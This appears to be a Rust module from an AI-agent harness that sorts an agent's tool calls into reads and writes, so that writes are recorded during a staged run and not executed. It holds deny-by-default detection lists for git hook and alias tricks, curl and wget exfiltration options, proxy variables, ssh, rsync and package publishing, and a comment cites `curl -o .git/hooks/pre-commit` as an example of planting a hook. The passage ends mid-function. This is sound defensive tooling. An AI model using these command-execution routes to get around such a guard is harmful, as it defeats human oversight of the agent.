//! Which calls the irreversible step of a staged task records instead of running. Staging denies
//! by default: it lets through only the reads listed here, so a call it cannot read, a `gh`
//! subcommand it does not know or a git alias that pushes is recorded, never run.

use crate::guard::{
    Git, NAMED_TOOLS, NOTES, SCOPE, SIGN_IN_TOOLS, STDIN, TARGET, TEXT, TOOLS, WRITES, dry_run,
    gh_command, gh_request, help, positional, read, takes_value,
};

/// The `gh` calls a staged run lets through: each the leading positional words of a read.
const GH_READS: &[&[&str]] = &[
    &["pr", "view"],
    &["pr", "list"],
    &["pr", "diff"],
    &["pr", "checks"],
    &["pr", "status"],
    &["issue", "view"],
    &["issue", "list"],
    &["issue", "status"],
    &["run", "view"],
    &["run", "list"],
    &["run", "watch"],
    &["repo", "view"],
    &["release", "view"],
    &["release", "list"],
    &["workflow", "view"],
    &["workflow", "list"],
    &["label", "list"],
    &["search"],
    &["status"],
    &["auth", "status"],
];

/// The git built-ins that send nothing to a remote. A built-in's name cannot be an alias.
const GIT_LOCAL: &[&str] = &[
    "add",
    "am",
    "annotate",
    "apply",
    "archive",
    "bisect",
    "blame",
    "branch",
    "bundle",
    "cat-file",
    "check-attr",
    "check-ignore",
    "checkout",
    "cherry",
    "cherry-pick",
    "clean",
    "clone",
    "commit",
    "commit-tree",
    "config",
    "count-objects",
    "describe",
    "diff",
    "diff-files",
    "diff-index",
    "diff-tree",
    "fetch",
    "for-each-ref",
    "format-patch",
    "fsck",
    "gc",
    "grep",
    "hash-object",
    "help",
    "init",
    "log",
    "ls-files",
    "ls-remote",
    "ls-tree",
    "maintenance",
    "merge",
    "merge-base",
    "merge-file",
    "merge-tree",
    "mktree",
    "mv",
    "name-rev",
    "notes",
    "prune",
    "pull",
    "range-diff",
    "read-tree",
    "rebase",
    "reflog",
    "remote",
    "repack",
    "rerere",
    "reset",
    "restore",
    "rev-list",
    "rev-parse",
    "revert",
    "rm",
    "shortlog",
    "show",
    "show-branch",
    "show-ref",
    "sparse-checkout",
    "stash",
    "status",
    "submodule",
    "switch",
    "symbolic-ref",
    "tag",
    "update-index",
    "update-ref",
    "var",
    "verify-commit",
    "verify-tag",
    "version",
    "whatchanged",
    "worktree",
    "write-tree",
];

/// The git subcommands that send to a remote or a mail server.
const GIT_SENDS: &[&str] = &["push", "send-email", "svn", "p4"];

/// How many aliases deep git resolution goes before the call counts as a write.
const ALIASES: usize = 4;

/// The MCP tool name prefixes of a read, for a tool no built-in guard names.
const MCP_READS: &[&str] = &["get_", "list_", "search_", "read_"];

/// The tools of Priory's own server that act beyond the run: they start or steer other tasks, or
/// answer for a person.
const PRIORY_WRITES: &[&str] = &[
    "add",
    "finding",
    "check_later",
    "answer",
    "dismiss",
    "message",
    "hand_over",
    "runbook",
];

/// The `GIT_*` variables that cannot make git run a command or read another config.
const GIT_SAFE_ENV: &[&str] = &[
    "GIT_TERMINAL_PROMPT",
    "GIT_OPTIONAL_LOCKS",
    "GIT_AUTHOR_NAME",
    "GIT_AUTHOR_EMAIL",
    "GIT_AUTHOR_DATE",
    "GIT_COMMITTER_NAME",
    "GIT_COMMITTER_EMAIL",
    "GIT_COMMITTER_DATE",
];

/// Programs that send HTTP requests.
const HTTP: &[&str] = &["curl", "wget", "http", "https", "xh", "xhs"];

/// The tools that write the file their input names.
const FILE_TOOLS: &[&str] = &["Write", "Edit", "MultiEdit", "NotebookEdit"];

/// Programs that may publish outside the machine, or run one that does: `publishes` reads each.
const PUBLISHERS: &[&str] = &[
    "npm", "pnpm", "yarn", "npx", "corepack", "cargo", "twine", "gem", "docker", "podman",
];

/// The npm, pnpm and yarn subcommands that publish or change a registry account. Any other word
/// is a package script or a local command. `npm` is yarn's group of registry commands.
const PACKAGE_WRITES: &[&str] = &[
    "publish",
    "pub",
    "unpublish",
    "dist-tag",
    "deprecate",
    "owner",
    "access",
    "login",
    "adduser",
    "token",
    "team",
    "org",
    "hook",
    "star",
    "npm",
];

/// The npm, pnpm and yarn options that take the next word as their value.
const PACKAGE_VALUES: &[&str] = &[
    "--filter",
    "-F",
    "-C",
    "--dir",
    "--prefix",
    "--cwd",
    "--registry",
    "--loglevel",
    "--userconfig",
];

/// The short options that may take the next word as their value: `-w` takes one in npm and none
/// in pnpm, and `-j` takes one in `yarn workspaces foreach`. A long option off `PACKAGE_VALUES`
/// is read both ways too.
const PACKAGE_MAYBE_VALUES: &[&str] = &["-w", "-j"];

/// The cargo subcommands that publish to, or sign in to, a registry.
const CARGO_WRITES: &[&str] = &["publish", "yank", "owner", "login"];

/// The variables that name a program git runs to edit or page. A harmless pager is a read.
const EDITORS: &[&str] = &["EDITOR", "VISUAL", "GIT_EDITOR", "PAGER", "GIT_PAGER"];

/// Programs that only read the files they name, so naming a git path is not a write.
const READERS: &[&str] = &[
    "cat", "less", "more", "head", "tail", "grep", "egrep", "fgrep", "rg", "ls", "stat", "wc",
    "file", "diff", "cmp", "find", "du", "tree", "realpath", "readlink", "basename", "dirname",
    "echo", "printf", "test", "[", "[[", "cd", "pushd", "popd", "pwd", "true", "false", "jq",
];

/// The `hub` calls a staged run lets through, besides the git built-ins `git_sends` reads as
/// local: each the leading positional words of a read. A one-word entry matches only alone.
const HUB_READS: &[&[&str]] = &[
    &["browse"],
    &["compare"],
    &["ci-status"],
    &["sync"],
    &["issue"],
    &["release"],
    &["pr", "list"],
    &["pr", "show"],
    &["issue", "show"],
    &["issue", "labels"],
    &["release", "show"],
];

/// Every call in a tool call that the irreversible step of a staged task records instead of
/// running. `command` is a shell tool's command, `path` the file a file tool writes, and `git`
/// runs git to read aliases.
pub fn writes(tool: &str, command: Option<&str>, path: Option<&str>, git: Git) -> Vec<String> {
    if let Some(name) = tool.strip_prefix("mcp__") {
        return (!mcp_reads(name))
            .then(|| tool.to_owned())
            .into_iter()
            .collect();
    }
    // A file under `.git` can hold a setting or a hook that makes git run any command.
    if FILE_TOOLS.contains(&tool) {
        return path
            .filter(|path| git_path(path))
            .map(|path| format!("{tool} {path}"))
            .into_iter()
            .collect();
    }
    let Some(command) = command else {
        return Vec::new();
    };
    // Once a script sets a `GIT_*` variable, an editor or a pager that can run a command, every
    // later git call counts.
    let mut git_env = false;
    let mut scope = Scope::default();
    let mut found = Vec::new();
    for words in read(command) {
        match words[0].as_str() {
            SCOPE => scope.stdin = false,
            STDIN => scope.stdin = true,
            WRITES if scope.in_git || git_path(&words[1]) => {
                found.push(format!("> {}", words[1]));
            }
            TARGET if git_path(&words[1]) => found.push(format!("> {}", words[1])),
            _ => {}
        }
        let sets = match words[0].as_str() {
            TEXT => &words[1..],
            "export" | "declare" | "typeset" | "readonly" | "local" => &words[1..],
            _ => &[][..],
        };
        git_env |= sets.iter().any(|word| git_variable(word));
        scope.proxy |= sets.iter().any(|word| proxy_variable(word));
        if NOTES.contains(&words[0].as_str()) {
            continue;
        }
        // A `cd` into a git directory makes every later relative path a git path.
        if matches!(words[0].as_str(), "cd" | "pushd") {
            scope.in_git |= words[1..].iter().any(|word| git_path(word));
        }
        if writes_words(&words, scope, git) || words[0] == "git" && git_env {
            found.push(match words[0].strip_prefix('\0') {
                Some(note) => note.to_owned(),
                None => words.join(" "),
            });
        }
    }
    found
}

/// What the script before a command set up for it.
#[derive(Clone, Copy, Default)]
struct Scope {
    /// A redirection, a heredoc, a here-string or a pipe feeds the command.
    stdin: bool,
    /// The script set a proxy variable, which can send any HTTP call to another host.
    proxy: bool,
    /// The script changed into a git directory.
    in_git: bool,
}

/// Whether `word` sets a `GIT_*` variable other than the safe ones, or an editor or a pager
/// other than a harmless one.
fn git_variable(word: &str) -> bool {
    let Some((name, value)) = word.split_once('=') else {
        return false;
    };
    if EDITORS.contains(&name) {
        return !harmless(&format!("core.pager={value}"));
    }
    name.starts_with("GIT_") && !GIT_SAFE_ENV.contains(&name)
}

/// Whether `word` sets a proxy variable, such as `http_proxy` or `ALL_PROXY`.
fn proxy_variable(word: &str) -> bool {
    word.split_once('=').is_some_and(|(name, _)| {
        let name = name.to_ascii_lowercase();
        name.ends_with("_proxy") && name != "no_proxy"
    })
}

/// Whether a path holds a git setting or a hook: a git directory, a path that names `GIT_DIR`,
/// a `.gitconfig`, or git's directory under `~/.config` or `$XDG_CONFIG_HOME`. A `.git` file is
/// a worktree's pointer to its git directory, so writing one counts too.
fn git_path(path: &str) -> bool {
    let parts: Vec<&str> = path.split('/').collect();
    path.contains("GIT_DIR")
        || parts
            .iter()
            .any(|part| *part == ".git" || *part == ".gitconfig")
        || parts.windows(2).any(|pair| {
            (pair[0] == ".config" || pair[0].contains("XDG_CONFIG_HOME")) && pair[1] == "git"
        })
}

/// Whether an argument names a git path: as a word, as the value of `key=value` or
/// `--option=value`, or as a short option's attached value such as `-C.git`.
fn names_git_path(arg: &str) -> bool {
    // A pattern such as `tar --exclude=.git` leaves the git directory out.
    if ["--exclude=", "--exclude-dir="]
        .iter()
        .any(|option| arg.starts_with(option))
    {
        return false;
    }
    git_path(arg)
        || arg
            .split_once('=')
            .is_some_and(|(_, value)| git_path(value))
        || arg
            .strip_prefix('-')
            .filter(|rest| !rest.starts_with('-'))
            .and_then(|rest| rest.get(1..))
            .is_some_and(git_path)
}

/// A program's arguments other than the pattern after a bare `--exclude` or `--exclude-dir`, as
/// in `rsync --exclude .git`, which leaves the git directory out.
fn targets(args: &[String]) -> impl Iterator<Item = &str> {
    args.iter()
        .enumerate()
        .filter(|(at, _)| {
            !at.checked_sub(1).is_some_and(|before| {
                ["--exclude", "--exclude-dir"].contains(&args[before].as_str())
            })
        })
        .map(|(_, arg)| arg.as_str())
}

/// Whether one simple command may write outside the machine.
fn writes_words(words: &[String], scope: Scope, git: Git) -> bool {
    // The splitter's note for a script it could not read.
    if words[0].starts_with('\0') {
        return true;
    }
    // A program named by an expansion, or by a substitution, which leaves its word empty.
    if words[0].is_empty() || words[0].contains(['$', '`']) {
        return true;
    }
    // A program that names a git path may write a setting or a hook there, whatever else it does,
    // as `curl -o .git/hooks/pre-commit` does. A reader, git and the programs whose target
    // `file_targets` finds are judged below.
    let program = words[0].as_str();
    let judged =
        READERS.contains(&program) || matches!(program, "git" | "tee" | "cp" | "mv" | "sed");
    if !judged && targets(&words[1..]).any(names_git_path) {
        return true;
    }
    if help(words) {
        return false;
    }
    match program {
        "gh" => !gh_reads(words),
        "git" => git_sends(words, git, 0),
        "hub" => hub_sends(words, git),
        program if HTTP.contains(&program) => http_sends(words, scope),
        "tee" | "cp" | "mv" | "sed" => file_targets(words)
            .iter()
            .any(|path| scope.in_git || git_path(path)),
        "ssh" => true,
        "scp" | "rsync" => words[1..]
            .iter()
            .any(|arg| !arg.starts_with('-') && remote(arg)),
        program if PUBLISHERS.contains(&program) => publishes(words, scope, git),
        // `script -c` and `watch` run another command from an argument.
        "script" => words[1..].iter().any(|arg| {
            arg == "--command"
                || arg.starts_with('-') && !arg.starts_with("--") && arg.contains('c')
        }),
        "watch" => words[1..].iter().any(|arg| !arg.starts_with('-')),
        // `unwrap` keeps a shell's `-c` call only when its script came from a substitution.
        "sh" | "bash" | "zsh" | "dash" | "ksh" => words[1..]
            .iter()
            .any(|arg| arg.starts_with('-') && !arg.starts_with("--") && arg.contains('c')),
        program if program.starts_with("python") || program.starts_with("pypy") => {
            inline_script(words)
                || module(words).is_some_and(|inner| writes_words(&inner, scope, git))
        }
        // After a `cd` into a git directory, a program off the read list that names a path may
        // write a setting or a hook there.
        program if !READERS.contains(&program) => {
            words[1..]
                .iter()
                .any(|arg| scope.in_git && !arg.starts_with('-'))
                || inline_script(words)
        }
        _ => false,
    }
}

/// The module `python -m` runs, as a program with its arguments, or `None` for a script.
fn module(words: &[String]) -> Option<Vec<String>> {
    let mut args = words[1..].iter();
    while let Some(arg) = args.next() {
        if arg == "-m" {
            return Some(args.cloned().collect()).filter(|inner: &Vec<String>| !inner.is_empty());
        }
        if let Some(name) = arg.strip_prefix("-m") {
            let mut inner = vec![name.to_owned()];
            inner.extend(args.cloned());
            return Some(inner);
        }
        if !arg.starts_with('-') {
            return None;
        }
    }
    None
}

/// The files `tee`, `cp`, `mv` or `sed -i` writes. Other `sed` calls write none.
fn file_targets(words: &[String]) -> Vec<&str> {
    let args = &words[1..];
    let positionals = || args.iter().filter(|arg| !arg.starts_with('-'));
    match words[0].as_str() {
        "tee" => positionals().map(String::as_str).collect(),
        "cp" | "mv" => {
            let mut target = None;
            let mut rest = args.iter();
            while let Some(arg) = rest.next() {
                if let Some(dir) = arg.strip_prefix("--target-directory=") {
                    target = Some(dir);
                } else if arg == "-t" || arg == "--target-directory" {
                    target = rest.next().map(String::as_str);
                } else if let Some(dir) = arg.strip_prefix("-t").filter(|dir| !dir.is_empty()) {
                    target = Some(dir);
                }
            }
            target
                .or_else(|| positionals().next_back().map(String::as_str))
                .into_iter()
                .collect()
        }
        _ => {
            // `-i` may end a cluster such as `-Ei`, and `e`, `f` or `l` take the rest as a value.
            let mut in_place = false;
            let mut script = false;
            let mut files = Vec::new();
            let mut rest = args.iter();
            while let Some(arg) = rest.next() {
                if let Some(long) = arg.strip_prefix("--") {
                    let name = long.split('=').next().unwrap_or_default();
                    in_place |= name == "in-place";
                    if name == "expression" || name == "file" {
                        script = true;
                        if !long.contains('=') {
                            rest.next();
                        }
                    }
                } else if let Some(short) = arg.strip_prefix('-').filter(|short| !short.is_empty())
                {
                    for (at, letter) in short.char_indices() {
                        match letter {
                            'i' => in_place = true,
                            'e' | 'f' => script = true,
                            _ => {}
                        }
                        if "ief".contains(letter) || letter == 'l' {
                            if at + 1 == short.len() && letter != 'i' {
                                rest.next();
                            }
                            break;
                        }
                    }
                } else {
                    files.push(arg.as_str());
                }
            }
            match in_place {
                true => files.into_iter().skip(usize::from(!script)).collect(),
                false => Vec::new(),
            }
        }
    }
}

/// Whether an `scp` or `rsync` operand names another machine: `host:path`, `host::module` or a
/// URL.
fn remote(arg: &str) -> bool {
    arg.contains("://")
        || arg
            .split_once(':')
            .is_some_and(|(host, _)| !host.is_empty() && !host.contains('/'))
}

/// Whether a publishing program's call may publish, other than as a dry run. A package manager's
/// subcommand on `PACKAGE_WRITES` counts, and a program it runs is judged on its own.
fn publishes(words: &[String], scope: Scope, git: Git) -> bool {
    let args = &words[1..];
    if dry_run(args) {
        return false;
    }
    let positional = || args.iter().filter(|arg| !arg.starts_with('-'));
    // The program `npx`, `corepack` or an `exec` runs, after its own options.
    let inner = |rest: &[String]| {
        let mut rest = rest.iter().peekable();
        while let Some(arg) = rest.next_if(|arg| arg.starts_with('-')) {
            if ["-c", "--call"].contains(&arg.as_str()) {
                return true;
            }
            if ["-p", "--package"].contains(&arg.as_str()) {
                rest.next();
            }
        }
        let mut inner: Vec<String> = rest.cloned().collect();
        // `npm@latest` runs `npm`.
        if let Some(program) = inner.first_mut() {
            *program = unversioned(program).to_owned();
        }
        !inner.is_empty() && writes_words(&inner, scope, git)
    };
    // The same program's call with the words from `at` on.
    let again = |at: usize| {
        let mut rest = vec![words[0].clone()];
        rest.extend(args.iter().skip(at).cloned());
        rest.len() > 1 && publishes(&rest, scope, git)
    };
    match words[0].as_str() {
        "npx" | "corepack" => inner(args),
        "npm" | "pnpm" | "yarn" => {
            subcommands(args)
                .into_iter()
                .any(|at| match args[at].as_str() {
                    "exec" | "x" | "dlx" => inner(&args[at + 1..]),
                    // `yarn workspace web npm publish` runs `npm publish` in one workspace.
                    "workspace" if words[0] == "yarn" => again(at + 2),
                    "workspaces"
                        if words[0] == "yarn"
                            && args.get(at + 1).is_some_and(|next| next == "foreach") =>
                    {
                        again(at + 2)
                    }
                    // `pnpm recursive publish` is `pnpm -r publish`.
                    "recursive" | "multi" | "m" if words[0] == "pnpm" => again(at + 1),
                    sub => PACKAGE_WRITES.contains(&sub),
                })
        }
        "cargo" => positional().any(|arg| CARGO_WRITES.contains(&arg.as_str())),
        "docker" | "podman" => {
            positional().any(|arg| arg == "push")
                || args
                    .iter()
                    .any(|arg| arg == "--push" || arg.starts_with("--push="))
        }
        "twine" => positional().any(|arg| arg == "upload"),
        _ => positional().any(|arg| arg == "push"),
    }
}

/// A package name without its version: `npm@10` is `npm`, and `@scope/x@1` is `@scope/x`.
fn unversioned(name: &str) -> &str {
    match name.rfind('@') {
        Some(at) if at > 0 => &name[..at],
        _ => name,
    }
}

/// Where an npm, pnpm or yarn subcommand may stand: the first word that is neither an option nor
/// an option's value. After an option of `PACKAGE_MAYBE_VALUES`, or a long option off
/// `PACKAGE_VALUES` with no `=`, both readings count.
fn subcommands(args: &[String]) -> Vec<usize> {
    let mut found = Vec::new();
    let mut at = 0;
    while let Some(arg) = args.get(at) {
        if !arg.starts_with('-') {
            found.push(at);
            break;
        }
        let value = PACKAGE_VALUES.contains(&arg.as_str());
        let maybe = PACKAGE_MAYBE_VALUES.contains(&arg.as_str())
            || (!value && arg.starts_with("--") && !arg.contains('='));
        if maybe && args.get(at + 1).is_some_and(|next| !next.starts_with('-')) {
            found.push(at + 1);
        }
        at += 1 + usize::from(maybe || value);
    }
    found
}

/// Whether a `hub` call may write: anything but a read on the list, or a git built-in that sends
/// nothing.
fn hub_sends(words: &[String], git: Git) -> bool {
    let positional: Vec<&str> = words[1..]
        .iter()
        .filter(|arg| !arg.starts_with('-'))
        .map(String::as_str)
        .collect();
    let Some(first) = positional.first() else {
        return false;
    };
    let read = HUB_READS.iter().any(|read| match read.len() {
        1 => positional == *read,
        _ => positional.len() >= read.len() && read.iter().zip(&positional).all(|(a, b)| a == b),
    });
    if read {
        return false;
    }
    if GIT_LOCAL.contains(first) || GIT_SENDS.contains(first) {
        let mut as_git = vec!["git".to_owned()];
        as_git.extend(words[1..].iter().cloned());
        return git_sends(&as_git, git, 0);
    }
    true
}

/// Whether an interpreter runs a script given on its command line, which the hook cannot read.
fn inline_script(words: &[String]) -> bool {
    let program = words[0].as_str();
    let letters = match program {
        _ if program.starts_with("python") || program.starts_with("pypy") => "c",
        "node" | "nodejs" | "bun" => "ep",
        "perl" | "ruby" => "eE",
        "php" => "rBRFE",
        "deno" => return words.get(1).is_some_and(|word| word == "eval"),
        _ => return false,
    };
    words[1..].iter().any(|arg| match arg.strip_prefix("--") {
        Some(long) => {
            let name = long.split('=').next().unwrap_or_default();
            ["eval", "print", "command"].contains(&name)
        }
        None => arg
            .strip_prefix('-')
            .is_some_and(|short| short.chars().any(|c| letters.contains(c))),
    })
}

/// Whether an MCP tool is a read: a tool of Priory's own server, or one whose name reads.
fn mcp_reads(name: &str) -> bool {
    let Some((server, short)) = name.rsplit_once("__") else {
        return false;
    };
    let named = TOOLS.contains(&short)
        || SIGN_IN_TOOLS.contains(&short)
        || NAMED_TOOLS.iter().any(|(names, _)| names.contains(&short));
    server == "priory" && !PRIORY_WRITES.contains(&short)
        || server != "priory" && !named && MCP_READS.iter().any(|prefix| short.starts_with(prefix))
}

/// Whether a `gh` call is a read on the list, or a `gh api` call that sends no write.
fn gh_reads(words: &[String]) -> bool {
    let positional = positional(words);
    // A flag before the subcommand may take the next word, so the subcommand is unsure.
    if positional != gh_command(words) {
        return false;
    }
    if positional.is_empty() {
        return true;
    }
    if positional[0] == "api" {
        return match gh_request(words) {
            None => true,
            Some(request) => {
                request.endpoint == "graphql"
                    && !request.opaque
                    && words.iter().all(|word| !word.contains(['$', '`']))
                    && request
                        .fields
                        .iter()
                        .any(|field| field.starts_with("query="))
                    && request
                        .fields
                        .iter()
                        .all(|field| !field.contains("mutation"))
            }
        };
    }
    GH_READS.iter().any(|read| {
        positional.len() >= read.len() && read.iter().zip(&positional).all(|(a, b)| a == b)
    })
}

/// Whether a git call may send to a remote: a push, or a command git runs that Priory cannot read.
/// An alias is resolved first, and one Priory cannot resolve counts as sending.
fn git_sends(words: &[String], git: Git, depth: usize) -> bool {
    let mut dir = None;
    let mut args = words[1..].iter().enumerate();
    let (at, sub) = loop {
        let Some((at, arg)) = args.next() else {
            return false;
        };
        // A setting, another repository or another exec path can make git run any command.
        let option = arg
            .split_once('=')
            .map_or(arg.as_str(), |(option, _)| option);
        if ["--config-env", "--git-dir", "--work-tree", "--exec-path"].contains(&option)
            && (option != "--exec-path" || arg.contains('='))
            || arg.starts_with("-c") && arg != "-c"
        {
            return true;
        }
        if arg == "-c" {
            match args.next() {
                Some((_, setting)) if harmless(setting) => continue,
                _ => return true,
            }
        }
        if arg == "-C" {
            dir = args.next().map(|(_, dir)| dir.as_str());
        } else if takes_value("git", arg) {
            args.next();
        } else if !arg.starts_with('-') {
            break (at + 1, arg.as_str());
        }
    };
    let rest = &words[at + 1..];
    if runs_command(sub, rest) {
        return true;
    }
    if sub == "config" {
        return config_sets(rest);
    }
    if GIT_SENDS.contains(&sub) {
        return !dry_run(rest);
    }
    if GIT_LOCAL.contains(&sub) {
        return match sub {
            "submodule" => rest.iter().any(|arg| arg == "foreach"),
            "rebase" => rest
                .iter()
                .any(|arg| arg == "-x" || arg.starts_with("--exec") || arg.starts_with("-x")),
            "bisect" => rest.first().is_some_and(|arg| arg == "run"),
            _ => false,
        };
    }
    if depth >= ALIASES {
        return true;
    }
    let key = format!("alias.{sub}");
    let Some(alias) = git(dir, &["config", "--get", &key]) else {
        // Not a built-in and not an alias: a `git-<sub>` program, which Priory cannot read.
        return true;
    };
    if alias.starts_with('!') || alias.contains(['"', '\'', '\\', '$', '`']) {
        return true;
    }
    let mut expanded: Vec<String> = words[..at].to_vec();
    expanded.extend(alias.split_whitespace().map(str::to_owned));
    expanded.extend(rest.iter().cloned());
    git_sends(&expanded, git, depth + 1)
}

/// The `git -c` sections that only change how git prints. A key of `diff` that names a program
/// is not one of them.
const HARMLESS_SECTIONS: &[&str] = &["color.", "advice.", "log.", "diff."];

/// The pagers a `git -c` setting may name, with options only, or a boolean for `pager.<cmd>`.
const PAGERS: &[&str] = &["cat", "less", "more"];

/// Whether a `git -c key=value` setting only changes how git prints, so it cannot run a command.
fn harmless(setting: &str) -> bool {
    let (key, value) = setting.split_once('=').unwrap_or((setting, "true"));
    let key = key.to_ascii_lowercase();
    if key == "diff.external" || key.ends_with(".textconv") || key.ends_with(".command") {
        return false;
    }
    if key == "core.pager" || key.starts_with("pager.") {
        let mut words = value.split_whitespace();
        let boolean = ["true", "false", "yes", "no", "on", "off", "1", "0", ""]
            .contains(&value.to_ascii_lowercase().as_str());
        return boolean
            || words.next().is_some_and(|pager| PAGERS.contains(&pager))
                && words.all(|word| {
                    word.strip_prefix('-')
                        .is_some_and(|flags| flags.chars().all(|c| c.is_ascii_alphanumeric()))
                });
    }
    HARMLESS_SECTIONS
        .iter()
        .any(|section| key.starts_with(section))
}

/// Whether a git subcommand's options name a program or a config for it to run.
fn runs_command(sub: &str, args: &[String]) -> bool {
    const RUNS: &[&str] = &[
        "--upload-pack",
        "--receive-pack",
        "--exec",
        "--template",
        "--config",
    ];
    args.iter().any(|arg| {
        let option = arg
            .split_once('=')
            .map_or(arg.as_str(), |(option, _)| option);
        RUNS.contains(&option)
            || matches!(sub, "clone" | "ls-remote")
                && !arg.starts_with("--")
                && (arg.starts_with("-u") || arg.starts_with("-c"))
    })
}

/// Whether `git config` sets anything. Only a get of one key, or a listing, is a read.
fn config_sets(args: &[String]) -> bool {
    const READS: &[&str] = &[
        "--get",
        "--get-all",
        "--get-regexp",
        "--get-urlmatch",
        "--get-color",
        "--get-colorbool",
        "--list",
        "-l",
    ];
    const MODIFIERS: &[&str] = &[
        "--global",
        "--local",
        "--system",
        "--worktree",
        "--show-origin",
        "--show-scope",
        "-z",
        "--null",
        "--name-only",
        "--includes",
        "--no-includes",
        "--bool",
        "--int",
        "--bool-or-int",
        "--path",
        "--expiry-date",
    ];
    const VALUES: &[&str] = &["-f", "--file", "--blob", "--type", "--default"];
    let mut positional = Vec::new();
    let mut args = args.iter();
    while let Some(arg) = args.next() {
        let option = arg
            .split_once('=')
            .map_or(arg.as_str(), |(option, _)| option);
        if READS.contains(&option) {
            return false;
        } else if VALUES.contains(&option) {
            if !arg.contains('=') {
                args.next();
            }
        } else if arg.starts_with('-') && !MODIFIERS.contains(&option) {
            return true;
        } else if !arg.starts_with('-') {
            positional.push(arg.as_str());
        }
    }
    match positional.first() {
        Some(&("get" | "list")) => false,
        _ => positional.len() != 1,
    }
}

/// Whether an HTTP call sends a body, a method other than GET or HEAD, or a file, to a host other
/// than this machine. A call that sends counts as local only when Priory can name every host it
/// may reach, and the script set no proxy.
fn http_sends(words: &[String], scope: Scope) -> bool {
    let args = &words[1..];
    // curl's `--resolve` and `--connect-to` send a local name to another host.
    if words[0] == "curl"
        && args.iter().any(|arg| {
            let option = arg
                .split_once('=')
                .map_or(arg.as_str(), |(option, _)| option);
            option == "--resolve" || option == "--connect-to"
        })
    {
        return true;
    }
    let sends = match words[0].as_str() {
        "curl" => curl_sends(args),
        "wget" => wget_sends(args),
        _ => scope.stdin || httpie_sends(args),
    };
    sends
        && (scope.proxy
            || hosts(&words[0], args)
                .is_none_or(|hosts| hosts.is_empty() || !hosts.iter().all(|host| local(host))))
}

/// The long curl options whose value is not a host.
const CURL_LONG_VALUES: &[&str] = &[
    "--data",
    "--data-raw",
    "--data-binary",
    "--data-ascii",
    "--data-urlencode",
    "--json",
    "--form",
    "--form-string",
    "--header",
    "--request",
    "--output",
    "--user",
    "--user-agent",
    "--referer",
    "--cookie",
    "--cookie-jar",
    "--max-time",
    "--connect-timeout",
    "--retry",
    "--retry-delay",
    "--retry-max-time",
    "--write-out",
    "--cacert",
    "--capath",
    "--cert",
    "--key",
    "--range",
    "--oauth2-bearer",
    "--upload-file",
    "--config",
    "--output-dir",
    "--limit-rate",
    "--max-filesize",
    "--unix-socket",
];

/// The long curl options that take no value.
const CURL_FLAGS: &[&str] = &[
    "--silent",
    "--show-error",
    "--fail",
    "--fail-with-body",
    "--location",
    "--compressed",
    "--include",
    "--verbose",
    "--insecure",
    "--head",
    "--get",
    "--globoff",
    "--no-progress-meter",
    "--progress-bar",
    "--remote-name",
    "--http1.1",
    "--http2",
    "--ipv4",
    "--ipv6",
    "--no-buffer",
];

/// The short wget options that take a value.
const WGET_VALUES: &str = "eoaiBtOTwQPUlARDIX";

/// The long wget options whose value is not a host.
const WGET_LONG_VALUES: &[&str] = &[
    "--post-data",
    "--post-file",
    "--body-data",
    "--body-file",
    "--method",
    "--header",
    "--output-document",
    "--output-file",
    "--append-output",
    "--user-agent",
    "--user",
    "--password",
    "--execute",
    "--tries",
    "--timeout",
    "--wait",
    "--directory-prefix",
    "--input-file",
    "--load-cookies",
    "--save-cookies",
    "--progress",
];

/// The long wget options that take no value.
const WGET_FLAGS: &[&str] = &[
    "--quiet",
    "--no-verbose",
    "--verbose",
    "--server-response",
    "--spider",
    "--no-check-certificate",
    "--continue",
    "--timestamping",
    "--no-clobber",
    "--content-disposition",
    "--show-progress",
    "--inet4-only",
    "--inet6-only",
    "--no-cache",
    "--https-only",
    "--no-proxy",
];

/// Every argument of an HTTP call that may name a host it connects to, after any `scheme://`:
/// each word that is not an option or an option's value, and HTTPie's proxy. `None` when the
/// call may reach a host its words do not name: through a config file, an input file, a wgetrc
/// command, `--resolve`, `--connect-to`, a proxy, or a curl or wget long option Priory does not
/// know.
fn hosts<'a>(program: &str, args: &'a [String]) -> Option<Vec<&'a str>> {
    let httpie = !matches!(program, "curl" | "wget");
    let (short, long, flags, unsure): (&str, &[&str], &[&str], &str) = match program {
        "curl" => (
            "AbcCDeEHmoPQrtuUwyYzdFTKX",
            CURL_LONG_VALUES,
            CURL_FLAGS,
            "Kx",
        ),
        "wget" => (WGET_VALUES, WGET_LONG_VALUES, WGET_FLAGS, "ie"),
        _ => ("", HTTPIE_VALUES, &[], ""),
    };
    const UNSURE: &[&str] = &[
        "--config",
        "--input-file",
        "--execute",
        "--resolve",
        "--connect-to",
    ];
    let mut words: Vec<&str> = Vec::new();
    let mut rest = args.iter();
    let mut options = true;
    while let Some(arg) = rest.next() {
        if !options || !arg.starts_with('-') || arg == "-" {
            words.push(arg.as_str());
            continue;
        }
        if arg == "--" {
            options = false;
            continue;
        }
        if arg.starts_with("--") || httpie {
            let (option, value) = match arg.split_once('=') {
                Some((option, value)) => (option, Some(value)),
                None => (arg.as_str(), None),
            };
            let proxy =
                option.contains("proxy") && option != "--no-proxy" || option.starts_with("--socks");
            if proxy {
                return None;
            }
            if !httpie {
                if UNSURE.contains(&option) {
                    return None;
                }
                if option == "--url" {
                    words.extend(value.or_else(|| rest.next().map(String::as_str)));
                    continue;
                }
                if !long.contains(&option) && !flags.contains(&option) {
                    return None;
                }
            }
            if value.is_none() && long.contains(&option) {
                rest.next();
            }
            continue;
        }
        for (at, letter) in arg.char_indices().skip(1) {
            let value = &arg[at + letter.len_utf8()..];
            if unsure.contains(letter) {
                return None;
            }
            if short.contains(letter) {
                if value.is_empty() {
                    rest.next();
                }
                break;
            }
        }
    }
    if httpie {
        // A first word of letters before a URL is the method, and `a=b`, `a:=1`, `a==b` and
        // `a@file` are request items.
        if words.len() > 1 && words[0].chars().all(|c| c.is_ascii_alphabetic()) {
            words.remove(0);
        }
        words.retain(|word| !word.contains(['=', '@']));
    }
    let hosts = words
        .into_iter()
        .map(|host| {
            // HTTPie's `:port/path` names this machine.
            let host = host.split_once("://").map_or(host, |(_, rest)| rest);
            match host.strip_prefix(':') {
                Some(_) if httpie => "localhost",
                _ => host,
            }
        })
        .collect();
    Some(hosts)
}

/// Hosts on this machine, which a staged run may send to.
const LOCAL: &[&str] = &["localhost", "127.0.0.1", "[::1]"];

/// Whether a URL, after any `scheme://`, names a host on this machine.
fn local(rest: &str) -> bool {
    let authority = rest.split(['/', '?', '#']).next().unwrap_or_default();
    let host = authority
        .rsplit_once('@')
        .map_or(authority, |(_, host)| host);
    let host = match host.find(']') {
        Some(end) if host.starts_with('[') => &host[..=end],
        _ => host.split(':').next().unwrap_or_default(),
    };
